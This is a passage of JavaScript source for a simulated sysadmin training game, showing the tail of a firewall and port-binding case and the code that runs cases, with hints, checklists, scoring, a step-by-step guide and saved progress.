    { text: 'The firewall lets web-01 (10.0.5.24) reach port 3000', check: m => m.ufwAllows('10.0.5.24', 3000) && m.ufw.enabled },
    { text: 'The internet still cannot reach port 3000, and you keep SSH', check: m => m.ufw.enabled && !m.ufwAllows('198.51.100.9', 3000) && m.ufwAllows('10.0.5.99', 22) },
  ],
  hints: [
    'Test from web-01 and read the error carefully: <b>timed out</b> means a firewall dropped it; <b>connection refused</b> means nothing is listening there.',
    '<code>sudo ss -tlnp</code>: the API is bound to <code>127.0.0.1:3000</code>, which only accepts connections from the same machine.',
    'Change <code>HOST=127.0.0.1</code> to <code>HOST=0.0.0.0</code> in <code>/srv/api/.env</code> (sudo nano), then <code>sudo systemctl restart api</code>.',
    'Open the port only to the LAN: <code>sudo ufw allow from 10.0.5.0/24 to any port 3000 proto tcp</code>. Then test again from web-01.',
  ],
  learned: [
    '<b>Two different failures, two different messages.</b> <i>Refused</i> came back instantly from a host with nothing listening. <i>Timed out</i> means packets vanished, usually in a firewall.',
    '<b>127.0.0.1 is “this machine only”.</b> Binding to 0.0.0.0 (or the LAN address) is what lets other hosts connect.',
    '<b>Open ports to who needs them.</b> <code>from 10.0.5.0/24</code> lets the web tier in without putting the API on the internet.',
  ],
},
];

// ── Case runner UI ──────────────────────────────────────────────────────────
const TRACKS = { net: 'Network', sys: 'Sysadmin', sec: 'Security', it: 'IT Support' };
const store = { get: () => OpsProgress.get(), add: id => OpsProgress.add(id) };
const norm = s => String(s).trim().toLowerCase().replace(/^["'`]|["'`]$/g, '').replace(/\.$/, '');

// `opts.practice` runs a case object outside the levels (the sandbox): nothing is recorded as solved.
function openCase(id, root, opts = {}) {
  const cs = typeof id === 'object' ? id : CASES.find(c => c.id === id); if (!cs) return false;
  id = cs.id;
  const st = { answered: new Set(), hints: 0, solved: !opts.practice && store.get().includes(id), lost: false };
  // The optional step-by-step guide (walkthroughs.js). Practice runs never have one.
  const steps = opts.practice ? null : (window.OpsWalk || {})[id] || null;
  const gd = { on: false, used: false, i: 0, count: 0, warn: '' };
  const escH = t => String(t).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  let m, term, uiEdit;
  // A case in progress is saved as the commands you typed and the files you saved; cases are
  // deterministic, so replaying them rebuilds the same machine when you come back.
  const RUN = 'ops-run:' + id;
  const runLoad = () => { try { const v = JSON.parse(localStorage.getItem(RUN)); return v && v.v === 1 && Array.isArray(v.ev) ? v : null; } catch (e) { return null; } };
  const runSave = () => { try { localStorage.setItem(RUN, JSON.stringify(run)); } catch (e) { /* storage full or blocked */ } };
  const runClear = () => { try { localStorage.removeItem(RUN); } catch (e) { /* ignore */ } };
  let run = { v: 1, ev: [], secs: 0, hints0: 0 }, replaying = false, lastAt = Date.now();
  // Active time: gaps longer than two minutes count as two minutes, so a lunch break doesn't count.
  const tickTime = () => { const now = Date.now(); run.secs += Math.min((now - lastAt) / 1000, 120); lastAt = now; };
  const note = ev => { if (replaying || st.justSolved) return; tickTime(); run.ev.push(ev); if (run.ev.length <= 800) runSave(); };
  const stars = n => `<span class="stars s${n}" role="img" aria-label="${n} of 3 stars">${'★'.repeat(n)}${'☆'.repeat(3 - n)}</span>`;
  const mins = s => s < 60 ? `${Math.round(s)} s` : `${Math.round(s / 60)} min`;
  const allObj = () => [...(cs.questions || []).map((q, i) => ({ q: true, i, text: q.text, done: st.answered.has(i) })), ...cs.objectives.map(o => ({ text: o.text, done: !!o.check(m) }))];

  root.innerHTML = `
    <div class="case" data-track="${cs.track}">
      <aside class="ticket">
        ${opts.practice ? '' : `<a class="tk-back" href="#${{ net: 'network', sys: 'sysadmin', sec: 'security', it: 'support' }[cs.track]}">← ${TRACKS[cs.track]} cases</a>`}
        <div class="tk-id"><span>${cs.no}</span><span class="sev sev-${cs.sev}">${cs.sev}</span><span>${cs.level}</span><span>~${cs.minutes} min</span></div>
        <h1 class="tk-title">${cs.title}</h1>
        <dl class="tk-meta"><div><dt>Host</dt><dd>${cs.host}</dd></div><div><dt>Reported by</dt><dd>${cs.from}</dd></div></dl>
        <div class="tk-body">${cs.ticket.map(p => `<p>${p}</p>`).join('')}</div>
        ${steps ? `<section class="gd" id="gd" aria-label="How to solve it">
          <div class="gd-mode" role="group" aria-label="How do you want to solve it?"><button type="button" data-mode="self" aria-pressed="true">Solve it myself</button><button type="button" data-mode="guide" aria-pressed="false">Guide me step by step</button></div>
          <div class="gd-panel" id="gd-panel" hidden></div>
          <p class="gd-note" id="gd-note"></p>
        </section>` : ''}
        <h2 class="tk-h">Checklist <span id="tk-count"></span></h2>
        <ol class="tk-obj" id="tk-obj"></ol>
        <p class="tk-how">${cs.questions?.length ? 'Answer questions in the terminal with <code>submit your-answer</code>. Everything else is checked live as you work.' : 'Every item is checked against the live machine as you work.'}</p>
        <div class="tk-hints"><h2 class="tk-h">Hints</h2><ol id="tk-hint-list"></ol><button type="button" class="btn ghost sm" id="tk-hint">Show a hint</button></div>
        <section class="tk-learned" id="tk-learned" hidden><h2 class="tk-h">Debrief</h2><div class="tk-score" id="tk-score"></div>${cs.learned.map(l => `<p>${l}</p>`).join('')}</section>
        <div class="tk-actions"><button type="button" class="btn ghost sm" id="tk-reset">Reset the machine</button></div>
      </aside>
      <section class="console" aria-label="Terminal">
        <div class="con-bar"><span class="dots" aria-hidden="true"><i></i><i></i><i></i></span><span class="con-title">${cs.console || (cs.track === 'it' ? 'helpdesk console · ' + cs.host : 'ssh admin@' + cs.host)}</span><span class="con-state" id="con-state"></span></div>
        <div class="con-body" id="con-body"></div>
        <div class="con-lost" id="con-lost" hidden><p><b>Connection to ${cs.host} closed by remote host.</b></p><p>You enabled the firewall without allowing SSH from your own address, so it dropped your session. On a real server, this is where you call the data centre. Here, you can try again.</p><button type="button" class="btn" id="tk-retry">Reconnect with a fresh machine</button></div>
      </section>
    </div>`;

  const renderObj = () => {
    const list = allObj();
    root.querySelector('#tk-obj').innerHTML = list.map(o => `<li class="${o.done ? 'done' : ''}${o.q ? ' q' : ''}"><span class="tk-box" aria-hidden="true"></span><span>${o.q ? '<em>Question</em> ' : ''}${o.text}</span><span class="vh">${o.done ? '(done)' : '(open)'}</span></li>`).join('');
    const done = list.filter(o => o.done).length;
    root.querySelector('#tk-count').textContent = `${done}/${list.length}`;
    root.querySelector('#con-state').textContent = done === list.length ? 'resolved' : 'open';
    root.querySelector('#con-state').className = 'con-state ' + (done === list.length ? 'ok' : '');
    root.querySelector('#tk-hint-list').innerHTML = cs.hints.slice(0, st.hints).map(h => `<li>${h}</li>`).join('');
    const hb = root.querySelector('#tk-hint');
    hb.hidden = st.hints >= cs.hints.length;
    hb.textContent = st.hints ? `Next hint (${st.hints + 1} of ${cs.hints.length})` : `Show a hint (${cs.hints.length} available)`;
    if (done === list.length && !st.justSolved) {
      st.justSolved = true;
      root.querySelector('#tk-learned').hidden = false;
      tickTime(); runClear();
      let scoreLine = '';
      if (!opts.practice && !replaying) {
        const r = OpsScores.record(id, { hints: st.hints, secs: run.secs, cmds: run.ev.filter(e => e[0] === 'c').length, guided: gd.used });
        const what = `${r.run.guided ? 'with the step-by-step guide' : r.run.hints ? `${r.run.hints} hint${r.run.hints === 1 ? '' : 's'}` : 'no hints'} · ${mins(r.run.secs)} · ${r.run.cmds} commands`;
        scoreLine = ` ${stars(r.run.stars)} ${what}${r.improved ? ' · <b>new best</b>' : ''}`;
        paintScore(r.run.secs <= cs.minutes * 60 ? 'Faster than the estimate.' : '');
      }
      if (!st.solved && !opts.practice) { st.solved = true; store.add(id); }
      term?.printHTML((opts.practice ? '<b>✔ Every task is done.</b> Reset the machine to practise again.' : `<b>✔ All checks pass.</b> Ticket ${cs.no} can be closed. Read the debrief in the ticket.`) + (scoreLine ? `<br>${scoreLine}` : ''), 't-ok');
      if (!opts.practice && !replaying) window.dispatchEvent(new CustomEvent('ops-solved', { detail: { id, secs: run.secs, hints: st.hints, guided: gd.used, minutes: cs.minutes, sev: cs.sev } }));
    }
  };
  const lab = (name, args) => {
    if (name === 'objectives') return allObj().map(o => `[${o.done ? 'x' : ' '}] ${o.q ? 'Question: ' : ''}${o.text.replace(/<[^>]+>/g, '')}`).join('\n') + '\n';
    if (name === 'hint') { if (st.hints >= cs.hints.length) return 'No more hints. You have everything you need.\n'; st.hints++; renderObj(); return `Hint ${st.hints}: ${cs.hints[st.hints - 1].replace(/<br>/g, '\n').replace(/<[^>]+>/g, '').replace(/&amp;/g, '&')}\n`; }
    if (name === 'reset') { setTimeout(boot, 0); return ''; }
    if (name === 'submit') {
      const a = norm(args.join(' '));
      if (!a) return 'Usage: submit ANSWER   (for example: submit 192.0.2.1)\n';
      const qs = cs.questions || [];
      const hit = qs.findIndex((q, i) => !st.answered.has(i) && q.answers.some(x => norm(x) === a));
      if (hit >= 0) {
        const block = qs[hit].before?.(m); if (block) return block + '\n';
        st.answered.add(hit); qs[hit].onCorrect?.(m); return `Correct: ${qs[hit].text} → ${args.join(' ')}\n`;
      }
      const wrong = qs.map(q => q.wrong && Object.entries(q.wrong).find(([k]) => norm(k) === a)).find(Boolean);
      if (wrong) return wrong[1] + '\n';
      if (qs.some((q, i) => st.answered.has(i) && q.answers.some(x => norm(x) === a))) return 'Already answered.\n';
      return qs.length ? `“${args.join(' ')}” does not answer any open question. Open questions:\n${qs.filter((q, i) => !st.answered.has(i)).map(q => '  · ' + q.text).join('\n')}\n` : 'This case has no questions to submit; the checklist is checked automatically.\n';
    }
  };
  const paintScore = extra => {
    const b = OpsScores.get()[id], el = root.querySelector('#tk-score'); if (!el) return;
    el.innerHTML = b ? `<p>${stars(b.stars)} <b>Your best:</b> ${b.guided ? 'with the step-by-step guide' : b.hints ? `${b.hints} hint${b.hints === 1 ? '' : 's'}` : 'no hints'}, ${mins(b.secs)}, ${b.cmds} commands.${b.stars < 3 ? (b.guided ? ' Solve it on your own for up to three stars.' : ' Solve it with no hints for three stars.') : ''}${extra ? ' ' + extra : ''}</p>` : '';
  };

  // ── Step-by-step guide ──────────────────────────────────────────────────────
  // Each step moves on by itself when you run its command (or save the edit it describes);
  // Back and Next step let you move freely. A run counts as guided once you run a command with it on.
  const GPREF = 'ops-guide-pref';
  const pref = () => { try { return localStorage.getItem(GPREF); } catch (e) { return null; } };
  const setPref = v => { try { localStorage.setItem(GPREF, v); } catch (e) { /* storage blocked */ } };
  const gsave = () => { run.g = { on: gd.on, used: gd.used, i: gd.i, count: gd.count }; if (!replaying && !st.justSolved) runSave(); };
  const sameCmd = (a, b) => { const n = x => x.trim().replace(/\s+/g, ' '); return m?.ps ? n(a).toLowerCase() === n(b).toLowerCase() : n(a) === n(b); };
  const flat = t => String(t).split('\n').map(x => x.trim()).filter(Boolean).join('\n');
  const one = '<span class="stars s1" aria-label="1 of 3 stars">★☆☆</span>';
  const stepNote = () => { if (replaying || !gd.on || !steps?.[gd.i] || !term) return; const s = steps[gd.i]; term.printHTML(`<b>Step ${gd.i + 1} of ${steps.length}</b> · ${s.text.replace(/<pre[\s\S]*?<\/pre>/g, ' ')} <code>${escH(s.cmd)}</code>`, 't-note t-step'); };
  const renderGuide = () => {
    const box = root.querySelector('#gd'); if (!box) return;
    box.classList.toggle('on', gd.on);
    box.querySelectorAll('.gd-mode [data-mode]').forEach(b => b.setAttribute('aria-pressed', String((b.dataset.mode === 'guide') === gd.on)));
    const panel = root.querySelector('#gd-panel');
    root.querySelector('#gd-note').innerHTML = gd.on
      ? (gd.used ? `This run is guided, so solving it earns ${one}. Solve it on your own another time for up to three.` : `Guided solves earn ${one}. Switch back before you run anything to keep full stars.`)
      : (gd.used ? `You used the guide on this run, so it counts as guided (${one}).` : `Stuck, or new to this? The guide walks you through every step. Guided solves earn ${one}.`);
    panel.hidden = !gd.on;
    if (!gd.on) return;
    const s = steps[gd.i];
    if (!s) { panel.innerHTML = `<p class="gd-end"><b>That was the last step.</b> ${allObj().every(o => o.done) ? 'Every check passes: read the debrief below.' : 'If a check is still open, look at the checklist, or go back a step.'}</p><div class="gd-nav"><button type="button" class="btn ghost sm" data-g="prev">Back</button></div>`; return; }
    const left = s.times ? s.times - gd.count : 0;
    panel.innerHTML = `<div class="gd-head"><b>Step ${gd.i + 1} of ${steps.length}</b><span class="gd-bar" aria-hidden="true"><i style="width:${gd.i / steps.length * 100}%"></i></span></div>
      <p class="gd-text">${s.text}</p>
      <div class="gd-cmd"><code>${escH(s.cmd)}</code><button type="button" class="btn sm" data-g="type">Type it</button></div>
      ${s.change ? `<div class="gd-change"><b>In the editor:</b> ${s.change}</div>` : ''}
      ${s.times ? `<p class="gd-times">Run it ${left} more time${left === 1 ? '' : 's'}.</p>` : ''}
      ${s.look ? `<p class="gd-look"><b>Look for:</b> ${s.look}</p>` : ''}
      ${gd.warn ? `<p class="gd-warn" role="status">${gd.warn}</p>` : ''}
      <div class="gd-nav"><button type="button" class="btn ghost sm" data-g="prev"${gd.i ? '' : ' disabled'}>Back</button><button type="button" class="btn ghost sm" data-g="next">Next step</button><button type="button" class="btn ghost sm gd-jump" data-g="jump">Terminal ↓</button></div>
      <button type="button" class="gd-off" data-mode="self">I’ll take it from here</button>`;
  };
  const go = i => { gd.i = Math.max(0, Math.min(steps.length, i)); gd.count = 0; gd.warn = ''; gd.base = null; gsave(); renderGuide(); stepNote(); };
  const setMode = on => { if (gd.on === on) return; gd.on = on; gd.warn = ''; setPref(on ? 'guide' : 'self'); gsave(); renderGuide(); if (on) stepNote(); };
  const guideAfter = line => {
    if (!steps || !gd.on || replaying || line === '(editor)') return;
    gd.used = true;
    const s = steps[gd.i];
    if (s && !s.apply && sameCmd(line, s.cmd)) { if (s.times && ++gd.count < s.times) { gsave(); renderGuide(); return; } go(gd.i + 1); return; }
    gsave(); renderGuide();
  };
  const guideSaved = (before, after) => {
    if (!steps || !gd.on || replaying) return;
    const s = steps[gd.i]; if (!s?.apply) return;
    // Compare with the file as it was when this step began, so a wrong save can be corrected.
    gd.base ??= before;
    if (flat(s.apply(gd.base)) === flat(after) || flat(s.apply(before)) === flat(after)) go(gd.i + 1);
    else { gd.warn = 'Saved, but the file doesn’t match the change above yet. Open it again to fix it, or press Next step if you did it another way.'; renderGuide(); }
  };
  root.querySelector('#gd')?.addEventListener('click', e => {
    const b = e.target.closest('button'); if (!b) return;
    if (b.dataset.mode) setMode(b.dataset.mode === 'guide');
    const g = b.dataset.g;
    if (g === 'type') { const inp = root.querySelector('.t-in'); if (inp && !inp.disabled && steps[gd.i]) { inp.value = steps[gd.i].cmd; inp.focus({ preventScroll: true }); inp.setSelectionRange(inp.value.length, inp.value.length); if (matchMedia('(max-width: 960px)').matches) root.querySelector('.console').scrollIntoView({ block: 'start' }); } }
    if (g === 'next') go(gd.i + 1);
    if (g === 'prev') go(gd.i - 1);
    if (g === 'jump') { root.querySelector('.console').scrollIntoView({ block: 'start' }); root.querySelector('.t-in')?.focus({ preventScroll: true }); }
  });
  const boot = resume => {
    const saved = resume === true ? runLoad() : null;
    if (!saved) runClear();
    // Hints already seen still count after a reset or a resume.
    if (resume === true) st.hints = saved?.hints0 || 0;
    run = { v: 1, ev: [], secs: saved?.secs || 0, hints0: st.hints }; lastAt = Date.now();
    if (steps) {
      const g = saved?.g;
      if (g) Object.assign(gd, { on: !!g.on, used: !!g.used, i: g.i || 0, count: g.count || 0 });
      else { if (resume === true) gd.on = pref() === 'guide'; gd.i = 0; gd.count = 0; }
      gd.warn = ''; run.g = { on: gd.on, used: gd.used, i: gd.i, count: gd.count };
    }
    m = new Machine({ hostname: cs.host });
    cs.setup(m);
    if (!m.node('/etc/passwd')) m.write('/etc/passwd', m.passwd());
    st.answered = new Set(); st.justSolved = false; st.lost = false;
    root.querySelector('#con-lost').hidden = true;
    root.querySelector('#tk-learned').hidden = !st.solved;
    st.justSolved = false;
    const body = root.querySelector('#con-body');
    term = new OpsTerm.Terminal(body, m, {
      lab,
      after: line => {
        if (line !== '(editor)') note(['c', line]);
        renderObj();
        guideAfter(line);
        if (m.flags.lockedOut && !st.lost) { st.lost = true; root.querySelector('#con-lost').hidden = false; body.querySelector('.t-in').disabled = true; }
      },
    });
    term.print(m.banner ? m.banner : m.ps ? `PowerShell 7.4 · helpdesk console on ${m.hostname} · domain corp.example\nSigned in as corp\\it.admin (Helpdesk tier 1)` : `Linux ${cs.host} 6.1.0-27-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.115-1 x86_64\nLast login: Mon Nov 30 03:02:11 2026 from 10.0.5.99`, 't-dim');
    term.printHTML(`Ticket <b>${cs.no}</b> is assigned to you. Type <code>objectives</code> for the checklist, <code>help</code> for commands, <code>hint</code> if you are stuck.`, 't-note');
    st.justSolved = allObj().every(o => o.done);
    // Saving a file in the editor is recorded too, so it can be replayed.
    uiEdit = m.ui.edit;
    const recordEdit = o => uiEdit({ ...o, save: t => { const msg = o.save(t); note(['s', t]); guideSaved(o.text, t); return msg; } });
    m.ui.edit = recordEdit;
    if (saved?.ev.length) {
      replaying = true; let pending = null;
      m.ui.edit = o => { pending = o; };
      for (const [k, x] of saved.ev) {
        if (k === 'c') { pending = null; term.exec(x); }
        else if (k === 's' && pending) { term.print(pending.save(x), 't-dim'); pending = null; renderObj(); }
        else if (k === 'h') lab('hint');
        run.ev.push([k, x]);
        if (st.lost) break;
      }
      m.ui.edit = recordEdit; replaying = false;
      const n = saved.ev.filter(e => e[0] === 'c').length;
      term.printHTML(`<b>Resumed where you left off</b>: ${n} command${n === 1 ? '' : 's'} replayed. <button type="button" class="t-link" data-restart>Start over</button>`, 't-note');
      body.querySelector('[data-restart]')?.addEventListener('click', () => boot());
      if (pending) recordEdit(pending);
      st.justSolved = allObj().every(o => o.done);
    }
    renderObj();
    if (st.solved) paintScore('');
    if (steps) { if (saved?.g) Object.assign(gd, { i: saved.g.i || 0, count: saved.g.count || 0 }); renderGuide(); stepNote(); }
    setTimeout(() => body.querySelector('.t-in')?.focus({ preventScroll: true }), 50);
  };
  root.querySelector('#tk-hint').addEventListener('click', () => { const t = lab('hint'); term.print(t, 't-note'); note(['h']); });
  root.querySelector('#tk-reset').addEventListener('click', () => boot());
  root.querySelector('#tk-retry').addEventListener('click', () => boot());
  boot(true);
  return cs;
}

window.OpsCases = { CASES, TRACKS, open: openCase, solved: () => store.get(), nginxErrors, helpers: { addNginx, rng, pick, two, render, normalTraffic, accessLine, sshFail } };
})();
